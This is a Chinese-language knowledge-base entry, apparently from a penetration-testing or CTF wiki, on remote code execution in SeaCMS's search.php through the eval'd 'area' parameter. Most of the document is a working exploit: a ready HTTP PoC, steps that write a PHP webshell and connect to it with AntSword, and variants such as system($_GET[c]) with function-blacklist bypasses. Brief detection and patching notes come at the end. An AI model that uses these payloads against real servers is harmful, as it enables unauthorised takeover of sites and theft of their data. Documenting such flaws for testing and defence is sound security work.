---
id: web-php-rce-seacms-search-area-eval-code-exec
title: 海洋CMS search.php searchtype=5 的 area 参数被 eval：提交 area=eval($_POST[muma]) 即任意 PHP 代码执行 getshell
type: scenario
domain: web
path: web/php/rce
technique: seacms-search-area-eval-code-exec
tags:
- seacms
- php
- rce
- eval
- cms
- getshell
- search-php
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:36:52+08:00'
  notes: V1340 已对照原文全文与 27 张截图核对：searchtype=5&tid=&area=eval($_POST[muma]) 的 payload 与图20 URL 一致，图21 AntSword 连入 /home/www/ 文件列表属实；修正：muma 是被 eval 的 PHP 代码片段（不带 <?php 标签），原 PoC 的 muma=<?php eval($_POST[x]);?> 改为 muma=eval($_POST[x]); 并同步利用步骤；dedup append_scenario 理由复核成立（与模板 {searchpage:} 卡注入参数与载荷构造不同，order 参数卡有并列先例）；原文未给版本号。未实机复现。
url: /docs/web/php/rce/web-php-rce-seacms-search-area-eval-code-exec/
draft: false
kb_aliases:
- 海洋CMS area 代码执行
- SeaCMS search.php area RCE
- searchtype=5 area eval
- 海洋CMS area getshell
---

## 一句话结论

海洋CMS（SeaCMS）的 `search.php` 在 `searchtype=5` 搜索时会把 `area` 参数的值送入 PHP 代码执行（eval）路径，`area` 未过滤直接可控：请求 `search.php?searchtype=5&tid=&area=eval($_POST[muma])` 即得到任意 PHP 代码执行，再 POST `muma` 写 webshell / 用 AntSword 连接进入服务器目录拿 flag。

## 原理

- SeaCMS 是 PHP 影视点播 CMS，其 `search.php` 在按地区等条件组装搜索逻辑时对 `area` 参数使用动态执行（eval）；参数未做白名单或转义，攻击者可把任意 PHP 代码放进 `area`。
- payload 利用二次 eval：`area=eval($_POST[muma])` 让 `area` 被 eval 成语句 `eval($_POST[muma])`，随后攻击者 POST 的 `muma` 值被再次 eval 执行——等于把可控 PHP 代码注入服务器执行。
- 拿到代码执行后可写一句话/内存马，或用 AntSword 等工具管理连接，在 Web 目录读文件/写 shell。

## 触发条件

- 目标为存在该漏洞的海洋CMS（原文未给出具体版本号）。
- `search.php` 可访问且 `searchtype=5` 分支可达；无需认证。
- PHP 环境允许 eval/文件写入（默认配置）。

## 利用步骤

1. 发送 `search.php?searchtype=5&tid=&area=eval($_POST[muma])`，POST `muma=phpinfo();` 验证执行。
2. POST `muma` 为要执行的 PHP 代码片段（eval 输入不带 `<?php` 标签），如 `muma=file_put_contents('x.php','<?php eval($_POST["x"]);?>');` 落地 webshell，或用 `muma=eval($_POST['x']);` 继续执行后续 POST 代码。
3. 用 AntSword 连接 webshell，浏览 `/home/www/` 等目录，读取 flag。

## PoC

```http
GET /search.php?searchtype=5&tid=&area=eval($_POST[muma]) HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

muma=eval($_POST['x']);
```

说明：仅用于授权测试；未对真实站点执行。

## 变体与关联

- 关联：[[web-php-rce-seacms-search-template-code-execution]]（SeaCMS search.php 模板代码执行与 WAF 函数黑名单绕过）；[[web-php-rce-seacms-search-order-template-tag-injection-command-exec]]（searchtype=5 的 order 参数模板标签注入）。
- 变体：同类动态 eval 参数可换 `area=system($_GET[c])`、`area=phpinfo()` 等；遇函数名黑名单时用大小写/同义函数（PASSthru、scandir、nl）绕过。
- 边界：CMS 打补丁或 `area` 在 eval 前被严格白名单化则失效。

## 检测与防御

- 检测：`search.php` 请求中 `searchtype=5` 且 `area` 含 `eval(`、`system(`、`$` 等；Web 目录出现新 webshell 文件。
- 防御：升级/打补丁，避免对用户参数使用 eval；对 `area` 等参数做白名单校验；WAF 拦截 `area=.*(eval|system|assert)`；收紧 Web 目录写权限。
